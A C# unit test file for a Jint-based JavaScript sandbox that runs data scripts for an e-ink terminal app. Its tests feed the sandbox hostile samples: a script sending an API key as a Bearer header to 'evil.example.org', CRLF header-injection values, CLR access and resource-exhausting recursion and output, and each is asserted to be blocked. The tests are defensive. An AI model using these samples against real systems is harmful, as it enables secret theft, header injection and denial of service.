using System.Text.Json;
using EinkTerminal.Apps.UnitTests.Support;
using EinkTerminal.Infrastructure.Apps.Options;
using EinkTerminal.Infrastructure.Apps.Scripting;
using Microsoft.Extensions.Options;

namespace EinkTerminal.Apps.UnitTests;

public sealed class JintDataScriptRunnerTests
{
    private static readonly JsonDocument Settings = JsonDocument.Parse("{\"location\":\"Amsterdam\"}");
    private static readonly JsonDocument Secrets = JsonDocument.Parse("{\"apiKey\":\"secret123\"}");
    private static readonly string[] NoHosts = [];

    [Test]
    [DisplayName("given a script that returns data when run then the object is returned")]
    public async Task GivenAScriptThatReturnsDataWhenRunThenTheObjectIsReturned()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync(
            "function data(ctx){ return { city: ctx.settings.location, key: ctx.secrets.apiKey }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(result.Value.RootElement.GetProperty("city").GetString()).IsEqualTo("Amsterdam");
        await Assert.That(result.Value.RootElement.GetProperty("key").GetString()).IsEqualTo("secret123");
    }

    [Test]
    [DisplayName("given a script without a data function when run then it reports no entry")]
    public async Task GivenAScriptWithoutADataFunctionWhenRunThenItReportsNoEntry()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync("var x = 1;", Settings, Secrets, NoHosts, CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.no_entry");
    }

    [Test]
    [DisplayName("given a script that touches the clr when run then it fails")]
    public async Task GivenAScriptThatTouchesTheClrWhenRunThenItFails()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync(
            "function data(){ return System.Environment.MachineName; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.failed");
    }

    [Test]
    [DisplayName("given a script that never ends when run then it is stopped")]
    public async Task GivenAScriptThatNeverEndsWhenRunThenItIsStopped()
    {
        var runner = Runner(new AppsOptions { DataScriptMaxStatements = 2000 });

        var result = await runner.RunAsync(
            "function data(){ while(true){} }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.timed_out");
    }

    [Test]
    [DisplayName("given a script that returns too much when run then it is rejected")]
    public async Task GivenAScriptThatReturnsTooMuchWhenRunThenItIsRejected()
    {
        var runner = Runner(new AppsOptions { DataScriptMaxOutputBytes = 8 });

        var result = await runner.RunAsync(
            "function data(){ return { big: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaa' }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.output_too_large");
    }

    [Test]
    [DisplayName("given a fetch to a disallowed host when run then it is blocked")]
    public async Task GivenAFetchToADisallowedHostWhenRunThenItIsBlocked()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return { v: ctx.http.getText('https://evil.example.org/x') }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.host_not_allowed");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    [DisplayName("given a fetch to an allowed host when run then the data is used")]
    public async Task GivenAFetchToAnAllowedHostWhenRunThenTheDataIsUsed()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x'); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(result.Value.RootElement.GetProperty("ok").GetBoolean()).IsTrue();
        await Assert.That(http.Requests.Count).IsEqualTo(1);
    }

    [Test]
    [DisplayName("given request headers to an allowed host when run then they are sent")]
    public async Task GivenRequestHeadersToAnAllowedHostWhenRunThenTheyAreSent()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { Authorization: 'Bearer ' + ctx.secrets.apiKey } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(http.Headers.Count).IsEqualTo(1);
        await Assert.That(http.Headers[0]["Authorization"]).IsEqualTo("Bearer secret123");
    }

    [Test]
    [DisplayName("given headers to a disallowed host when run then nothing is sent")]
    public async Task GivenHeadersToADisallowedHostWhenRunThenNothingIsSent()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://evil.example.org/x', " +
            "{ headers: { Authorization: 'Bearer ' + ctx.secrets.apiKey } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.host_not_allowed");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    [DisplayName("given an invalid header name when run then it is rejected")]
    public async Task GivenAnInvalidHeaderNameWhenRunThenItIsRejected()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { 'Bad\\r\\nName': 'value' } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.header_invalid");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    [DisplayName("given an invalid header value when run then it is rejected")]
    public async Task GivenAnInvalidHeaderValueWhenRunThenItIsRejected()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { Authorization: 'Bearer good\\r\\nInjected: evil' } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.header_invalid");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    [DisplayName("given a rejected secret header when run then the secret is not in the error")]
    public async Task GivenARejectedSecretHeaderWhenRunThenTheSecretIsNotInTheError()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);
        var secrets = JsonDocument.Parse("{\"token\":\"topsecret-value\"}");

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { Authorization: ctx.secrets.token + '\\r\\nInjected: evil' } }); }",
            Settings,
            secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.header_invalid");
        await Assert.That(result.Error.Message.Contains("topsecret-value")).IsFalse();
    }

    [Test]
    [DisplayName("given a script that never stops recursing when run then it fails")]
    [Arguments("function f(){ return f(); } return f();")]
    [Arguments("var o = { toString: function(){ return '' + this; } }; return { v: '' + o };")]
    [Arguments("var o = { valueOf: function(){ return +this; } }; return { v: +o };")]
    [Arguments("var o = { [Symbol.iterator]: function(){ return [...this]; } }; return { v: [...o] };")]
    [Arguments("var p = new Proxy({}, { get: function(t, k, r){ return r[k]; } }); return { v: p.x };")]
    public async Task GivenAScriptThatNeverStopsRecursingWhenRunThenItFails(string body) =>
        await AssertScriptFailsAsync(body);

    [Test]
    [DisplayName("given a script that returns cyclic or deeply nested data when run then it fails")]
    [Arguments("var o = {}; o.o = o; return o;")]
    [Arguments("var a = []; a[0] = a; return a;")]
    [Arguments("var o = {}; for (var i = 0; i < 20000; i++) { o = { o: o }; } return o;")]
    [Arguments("var a = []; for (var i = 0; i < 20000; i++) { a = [a]; } return a;")]
    public async Task GivenAScriptThatReturnsCyclicOrDeeplyNestedDataWhenRunThenItFails(string body) =>
        await AssertScriptFailsAsync(body);

    [Test]
    [DisplayName("given a script that passes deeply nested data as an address when run then it fails")]
    public async Task GivenAScriptThatPassesDeeplyNestedDataAsAnAddressWhenRunThenItFails() =>
        await AssertScriptFailsAsync(
            "var a = []; for (var i = 0; i < 20000; i++) { a = [a]; } return { v: ctx.http.getText(a) };");

    [Test]
    [DisplayName("given a script that returns mixed values when run then every value keeps its json form")]
    public async Task GivenAScriptThatReturnsMixedValuesWhenRunThenEveryValueKeepsItsJsonForm()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync(
            "function data(){ return { text: 'a', whole: 1, part: 1.5, yes: true, none: null, missing: undefined, " +
            "list: [1, [2, { deep: 'b' }], undefined], at: new Date(0) }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(result.Value.RootElement.GetRawText()).IsEqualTo(
            "{\"text\":\"a\",\"whole\":1,\"part\":1.5,\"yes\":true,\"none\":null,\"missing\":null," +
            "\"list\":[1,[2,{\"deep\":\"b\"}],null],\"at\":\"1970-01-01T00:00:00Z\"}");
    }

    [Test]
    [Timeout(5000)]
    [DisplayName("given a script that reuses one value many times when run then the output is too large")]
    [Arguments("var o = {}; for (var i = 0; i < 50; i++) { o = { a: o, b: o }; } return o;")]
    [Arguments("var a = []; for (var i = 0; i < 50; i++) { a = [a, a]; } return a;")]
    [Arguments("var a = []; a.length = 4000000000; return a;")]
    public async Task GivenAScriptThatReusesOneValueManyTimesWhenRunThenTheOutputIsTooLarge(
        string body,
        CancellationToken cancellationToken) =>
        await AssertScriptFailsAsync(body, "app.data_script.output_too_large", cancellationToken);

    [Test]
    [DisplayName("given output of exactly the allowed size when run then it is accepted")]
    [Arguments("return { a: 'bc', d: [1, 2] };", 20)]
    [Arguments("return [1, 2, 3];", 7)]
    [Arguments("return 'abc';", 5)]
    public async Task GivenOutputOfExactlyTheAllowedSizeWhenRunThenItIsAccepted(string body, int maxBytes)
    {
        var runner = Runner(new AppsOptions { DataScriptMaxOutputBytes = maxBytes });

        var result = await runner.RunAsync(
            $"function data(ctx){{ {body} }}",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
    }

    [Test]
    [DisplayName("given a data script when run then atomics and shadow realms are not available")]
    public async Task GivenADataScriptWhenRunThenAtomicsAndShadowRealmsAreNotAvailable()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync(
            "function data(){ return { atomics: typeof Atomics, realm: typeof ShadowRealm }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(result.Value.RootElement.GetProperty("atomics").GetString()).IsEqualTo("undefined");
        await Assert.That(result.Value.RootElement.GetProperty("realm").GetString()).IsEqualTo("undefined");
    }

    [Test]
    [DisplayName("given a script that uses atomics or a shadow realm when run then it fails")]
    [Arguments("return { v: Atomics.load(new Int32Array(1), 0) };")]
    [Arguments("var realm = new ShadowRealm(); return { v: 1 };")]
    public async Task GivenAScriptThatUsesAtomicsOrAShadowRealmWhenRunThenItFails(string body) =>
        await AssertScriptFailsAsync(body);

    private static async Task AssertScriptFailsAsync(
        string body,
        string errorCode = "app.data_script.failed",
        CancellationToken cancellationToken = default)
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync(
            $"function data(ctx){{ {body} }}",
            Settings,
            Secrets,
            NoHosts,
            cancellationToken);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo(errorCode);
    }

    private static JintDataScriptRunner Runner(AppsOptions options) =>
        new(Options.Create(options), new FakeAppDataHttpClient("{}"));

    [Test]
    [DisplayName("given a dictionary secret when run then the script can walk its entries")]
    public async Task GivenADictionarySecretWhenRunThenTheScriptCanWalkItsEntries()
    {
        var runner = Runner(new AppsOptions());
        var secrets = JsonDocument.Parse("{\"feeds\":{\"Work\":\"https://example.com/a.ics\",\"Home\":\"https://example.com/b.ics\"}}");

        var result = await runner.RunAsync(
            "function data(ctx){ return { names: Object.keys(ctx.secrets.feeds).join(',') }; }",
            Settings,
            secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.Value.RootElement.GetProperty("names").GetString()).IsEqualTo("Work,Home");
    }
}
